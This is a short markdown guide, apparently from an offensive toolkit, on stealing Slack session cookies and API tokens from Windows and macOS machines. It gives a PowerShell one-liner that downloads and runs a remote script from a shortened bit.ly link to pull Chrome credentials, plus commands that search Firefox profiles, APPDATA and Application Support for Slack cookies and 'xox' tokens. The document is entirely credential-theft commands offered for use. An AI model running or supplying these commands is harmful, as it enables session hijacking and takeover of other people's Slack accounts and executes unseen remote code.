# Obtaining the Browser Session Cookie (dCookie)

## From Chrome on Windows using PowerShell

```powershell -ex b -c "IEX((new-object net.webclient).downloadstring('https://bit.ly/2OMBArT'));Get-ChromeCreds -SlackExtract"```

## From Firefox on Windows

```(dir -Recurse $env:APPDATA\Mozilla\Firefox\Profiles\ | select-string -ErrorAction Ignore -Pattern "(?<=slack.comd)(.*)(?=.slack.com)").matches.value```

# Obtaining the API Token (SlackToken)

## From Mac OS X

```grep --colour -Eoair "xox[a-z]-[0-9a-f-]+" ~/Library/Application\ Support 2> /dev/null```

## From Windows cmd.exe

```(dir -Recurse $env:APPDATA\ | select-string -ErrorAction Ignore -Pattern "xox[a-z]-[0-9a-f-]+" ).matches.value```



